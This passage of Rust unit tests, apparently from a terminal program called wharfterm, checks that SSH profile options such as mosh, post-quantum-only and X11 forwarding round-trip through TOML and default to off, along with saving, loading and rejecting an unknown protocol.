    #[test]
    fn mosh_round_trips_and_defaults_to_off() {
        let plain = "[[profile]]\nname = \"a\"\nprotocol = \"ssh\"\nhost = \"h\"\n";
        let mosh = |text: &str| {
            let file = ProfileFile::parse(text).unwrap();
            let on = matches!(file.profiles[0].target, Target::Ssh { mosh: true, .. });
            (on, file.to_toml().contains("mosh"))
        };
        assert_eq!(mosh(plain), (false, false));
        assert_eq!(mosh(&format!("{plain}mosh = true\n")), (true, true));
    }

    #[test]
    fn post_quantum_only_round_trips_and_defaults_to_off() {
        let only = |text: &str| match &ProfileFile::parse(text).unwrap().profiles[0].target {
            Target::Ssh { post_quantum_only, .. } => *post_quantum_only,
            other => panic!("{other:?}"),
        };
        let plain = "[[profile]]\nname = \"a\"\nprotocol = \"ssh\"\nhost = \"h\"\n";
        let text = format!("{plain}post_quantum_only = true\n");
        assert!(only(&text) && only(&ProfileFile::parse(&text).unwrap().to_toml()));
        assert!(!only(plain));
        assert!(!ProfileFile::parse(plain).unwrap().to_toml().contains("post_quantum"));
    }

    #[test]
    fn x11_round_trips_and_defaults_to_off() {
        let text = "[[profile]]\nname = \"a\"\nx11 = true\nprotocol = \"ssh\"\nhost = \"h\"\n";
        let file = ProfileFile::parse(text).unwrap();
        assert!(file.profiles[0].x11);
        assert_eq!(ProfileFile::parse(&file.to_toml()).unwrap(), file);
        let plain = ProfileFile::parse(&text.replace("x11 = true\n", "")).unwrap();
        assert!(!plain.profiles[0].x11);
        assert!(!plain.to_toml().contains("x11"));
    }

    #[test]
    fn saves_loads_and_finds() {
        let dir =
            std::env::temp_dir().join(format!("wharfterm-profile-test-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let path = dir.join("nested").join(FILE_NAME);

        // No file yet: an empty list, not an error.
        assert_eq!(ProfileFile::load(&path).unwrap(), ProfileFile::default());

        let file = ProfileFile::parse(SAMPLE).unwrap();
        file.save(&path).unwrap(); // creates the directories
        file.save(&path).unwrap(); // replaces an existing file
        let loaded = ProfileFile::load(&path).unwrap();
        assert_eq!(loaded, file);
        assert_eq!(loaded.find("debug port").map(|p| &p.group), Some(&String::new()));
        assert!(loaded.find("Debug Port").is_none());
        let names: Vec<_> = std::fs::read_dir(path.parent().unwrap())
            .unwrap()
            .map(|entry| entry.unwrap().file_name())
            .collect();
        assert_eq!(names, [FILE_NAME], "the temporary file is gone");

        std::fs::write(&path, "[[profile]]\nname = 3\n").unwrap();
        assert!(matches!(ProfileFile::load(&path), Err(crate::Error::Profile(_))));
        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn rejects_unknown_protocol() {
        let bad = "[[profile]]\nname = \"x\"\nprotocol = \"carrier-pigeon\"\n";
        assert!(ProfileFile::parse(bad).is_err());
    }
}
